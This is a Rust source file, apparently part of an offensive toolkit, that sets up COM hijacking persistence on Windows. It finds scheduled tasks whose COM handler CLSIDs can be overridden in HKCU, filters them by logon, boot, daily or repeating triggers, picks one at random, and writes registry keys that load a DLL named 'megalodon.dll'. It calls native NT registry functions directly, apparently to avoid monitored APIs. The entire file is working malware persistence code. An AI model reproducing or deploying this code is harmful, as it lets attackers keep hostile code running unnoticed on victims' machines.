use crate::com::task_scheduler::*;
use crate::nt::kernel_objects::close::nt_close;
use crate::nt::memory::rtl_free_heap::rtl_free_self_process_heap;
use crate::nt::registry::nt_open_key::{KEY_READ, KEY_WRITE, KEY_WOW64_64KEY, nt_open_key};
use crate::nt::registry::nt_query_value_key::*;
use crate::nt::registry::rtl_format_current_user_key_path::rtl_format_current_user_key_path;
use crate::nt::types::{LPVOID, UNICODE_STRING};
use crate::techniques::discovery::schedtasks::{ScheduledTask, TaskAction, get_scheduled_tasks};
use crate::{unicode_string, unicode_string_dyn};
use crate::utils::pick_random_index;
use crate::nt::registry::nt_create_key::*;
use crate::nt::registry::nt_set_value_key::*;
use crate::structures::peb::peb::*;

pub const DLL_NAME: &str = "megalodon.dll";

#[derive(Debug, Clone)]
pub struct ComCandidate {
    pub task: ScheduledTask,
    pub class_id: String,
    pub dll_path: String,
    pub threading_model: String
}

pub fn schedtask_trigger_filter(sched_task: ScheduledTask) -> bool {
    for trigger in sched_task.triggers.iter() {
        if (trigger.trigger_type == TASK_TRIGGER_DAILY
            || trigger.trigger_type == TASK_TRIGGER_LOGON
            || trigger.trigger_type == TASK_TRIGGER_BOOT)
            && trigger.enabled
        {
            return true;
        }
        if trigger.enabled && trigger.repetition_interval != "" && trigger.repetition_duration != ""
        {
            //esto molaria ajustarlo en el futuro
            return true;
        }
    }
    return false;
}

pub fn get_sched_com_candidates() -> Result<Vec<ComCandidate>, String> {
    let sched_tasks = get_scheduled_tasks()?;
    let mut candidates_v1: Vec<ScheduledTask> = Vec::new();

    for sched_task in sched_tasks {
        let has_com_handler = sched_task
            .actions
            .iter()
            .any(|action| matches!(action, TaskAction::ComHandler { .. }));
        if has_com_handler {
            candidates_v1.push(sched_task);
        }
    }

    let path = rtl_format_current_user_key_path()?;
    let hkcu_handle = nt_open_key(&path, KEY_READ, std::ptr::null_mut());
    let _ = rtl_free_self_process_heap(path.Buffer as LPVOID);
    let hkcu_handle = hkcu_handle?;
    let mut candidates_v2: Vec<ComCandidate> = Vec::new();

    for candidate_v1 in &candidates_v1 {
        // comprobamos sobre el mismo guid (una sched task puede tener mas de uno):
        // 1- no debe existir en HKCU (para ser hijackeable)
        // 2- que sea de 64 bits la dll y tenga inprocserver32 en HKLM (para ser hijackeable)
        for action in &candidate_v1.actions {
            if let TaskAction::ComHandler { class_id, .. } = action {
                let hkcu_subkey = format!("Software\\Classes\\CLSID\\{}", class_id);
                unicode_string_dyn!(hkcu_unicode, hkcu_subkey);

                let not_in_hkcu = //creamos un var que contrendra el resultado bool que sera true si no existe en hcku
                    match nt_open_key(&hkcu_unicode, KEY_READ | KEY_WOW64_64KEY, hkcu_handle) {
                        Ok(key_handle) => {
                            let _ = nt_close(key_handle);
                            false
                        }
                        Err(_) => true,
                    };

                if !not_in_hkcu {
                    continue;
                }

                let hklm_subkey = format!(
                    "\\Registry\\Machine\\Software\\Classes\\CLSID\\{}\\InprocServer32",
                    class_id
                );
                unicode_string_dyn!(hklm_unicode, hklm_subkey);

                if let Ok(key_handle) = nt_open_key(
                    &hklm_unicode,
                    KEY_READ | KEY_WOW64_64KEY,
                    std::ptr::null_mut(),
                ) {
                    let dll_path = match nt_query_value_key_string( //dll_path
                        key_handle,
                        &UNICODE_STRING::default(),
                    ) {
                        Ok(val) => val,
                        Err(_) => {
                            let _ = nt_close(key_handle);
                            continue;
                        }
                    };
                    let threading_model_unicode = unicode_string!("ThreadingModel");
                    let threading_model = //threading model
                        nt_query_value_key_string(key_handle, &threading_model_unicode)
                            .unwrap_or_default();

                    let _ = nt_close(key_handle);
                    candidates_v2.push(ComCandidate { //guardamos candidato con el dll_path y el threading model ya completo
                        task: candidate_v1.clone(),
                        class_id: class_id.clone(),
                        dll_path,
                        threading_model,
                    });
                }
            }
        }
    }

    let _ = nt_close(hkcu_handle);

    let mut candidates_v3: Vec<ComCandidate> = Vec::new();

    for candidate_v2 in &candidates_v2 {
        //filtramos por triggers que interesan
        if schedtask_trigger_filter(candidate_v2.task.clone()) {
            candidates_v3.push(candidate_v2.clone());
        }
    }

    for candidate_v3 in &candidates_v3 {
        println!(
            "[+] Candidato COM: {} ({})",
            candidate_v3.task.name, candidate_v3.class_id
        );
    }

    Ok(candidates_v3)
}

pub fn create_hcku_registry_keys(candidate: &ComCandidate) -> Result<(), String> {
    let hkcu_path = rtl_format_current_user_key_path()?;
    let hkcu_handle = nt_open_key(&hkcu_path, KEY_READ | KEY_WOW64_64KEY, std::ptr::null_mut());
    let _ = rtl_free_self_process_heap(hkcu_path.Buffer as LPVOID);
    let hkcu_handle = hkcu_handle?;

    let clsid_root_str = "Software\\Classes\\CLSID"; //creamos clave root por si acaso no hay nada com
    unicode_string_dyn!(clsid_root_unicode, clsid_root_str);
    let (clsid_root_handle, _) = match nt_create_key(
        &clsid_root_unicode,
        KEY_WRITE | KEY_READ | KEY_WOW64_64KEY,
        hkcu_handle,
        REG_OPTION_NON_VOLATILE,
    ) {
        Ok(res) => res,
        Err(e) => {
            let _ = nt_close(hkcu_handle);
            return Err(e);
        }
    };
    let _ = nt_close(hkcu_handle);

    unicode_string_dyn!(class_id_unicode, candidate.class_id); //creamos clave root + clsid
    let (class_handle, state) = match nt_create_key(
        &class_id_unicode,
        KEY_WRITE | KEY_READ | KEY_WOW64_64KEY,
        clsid_root_handle,
        REG_OPTION_NON_VOLATILE,
    ) {
        Ok(res) => res,
        Err(e) => {
            let _ = nt_close(clsid_root_handle);
            return Err(e);
        }
    };
    let _ = nt_close(clsid_root_handle);

    if state == REG_OPENED_EXISTING_KEY {
        let _ = nt_close(class_handle);
        return Err("[!] La clave ya existia, este error es raro y no debe de aparecer.".to_string());
    }

    let inproc_str = "InprocServer32"; //creamos clave root + clsid + inprocserver32 - > metemos dll + threadingmodel si hay
    unicode_string_dyn!(inproc_unicode, inproc_str);
    let (inproc_handle, _) = match nt_create_key(
        &inproc_unicode,
        KEY_WRITE | KEY_READ | KEY_WOW64_64KEY,
        class_handle,
        REG_OPTION_NON_VOLATILE,
    ) {
        Ok(res) => res,
        Err(e) => {
            let _ = nt_close(class_handle);
            return Err(e);
        }
    };
    let _ = nt_close(class_handle);
    

    let peb = match Peb::new() {
        Ok(peb) => peb,
        Err(e) => {
            let _ = nt_close(inproc_handle);
            return Err(e.to_string());
        }
    };
    let current_directory = match unsafe { peb.current_directory() } {
        Some(response) => response,
        None => {
            let _ = nt_close(inproc_handle);
            return Err(
                "[!] No se ha podido encontrar la ruta del ejecutable recorriendo la PEB, este error es raro."
                    .to_string(),
            );
        }
    };

    let dll_full_path = if current_directory.ends_with('\\') || current_directory.ends_with('/') {
        format!("{current_directory}{DLL_NAME}")
    } else {
        format!("{current_directory}\\{DLL_NAME}")
    };
    let dll_path_utf16: Vec<u8> = dll_full_path
        .encode_utf16()
        .chain(std::iter::once(0))
        .flat_map(|c| c.to_le_bytes())
        .collect();
    match nt_set_value_key(inproc_handle, &UNICODE_STRING::default(), REG_SZ, &dll_path_utf16) { //pensaba que era reg_binary, pero no es reg_sz
        Ok(_) => { },
        Err(e) => {
            let _ = nt_close(inproc_handle);
            return Err(e);
        }
    };

    if !candidate.threading_model.is_empty() {
        let tipo_valor_threading_model = unicode_string!("ThreadingModel");
        let threading_model_utf16: Vec<u8> = candidate // la func espera utf16
            .threading_model
            .encode_utf16()
            .chain(std::iter::once(0))
            .flat_map(|c| c.to_le_bytes())
            .collect();
        match nt_set_value_key(inproc_handle, &tipo_valor_threading_model, REG_SZ, &threading_model_utf16) {
            Ok(_) => { },
            Err(e) => {
                let _ = nt_close(inproc_handle);
                return Err(e);
            }
        };
    }

    let _ = nt_close(inproc_handle);

    Ok(())
}

pub fn dinamic_com() -> Result<(), String> {
    let candidates = get_sched_com_candidates()?;
    if candidates.is_empty() {
        return Err("[!] No se encontraron candidatos COM hijackables.".to_string());
    }
    let chosen_candidate = &candidates[pick_random_index(candidates.len())];
    println!(
        "[+] Candidato elegido: {} ({})",
        chosen_candidate.task.name, chosen_candidate.class_id
    );

    match create_hcku_registry_keys(chosen_candidate) {
        Ok(_) => println!("[+] Claves en el registro creadas, candidato hijackeado!"),
        Err(e) => {
            return Err(format!(
                "[!] Ha habido un error creando las claves del candidato a hijackear: {}.",
                e
            ));
        }
    }

    Ok(())
}
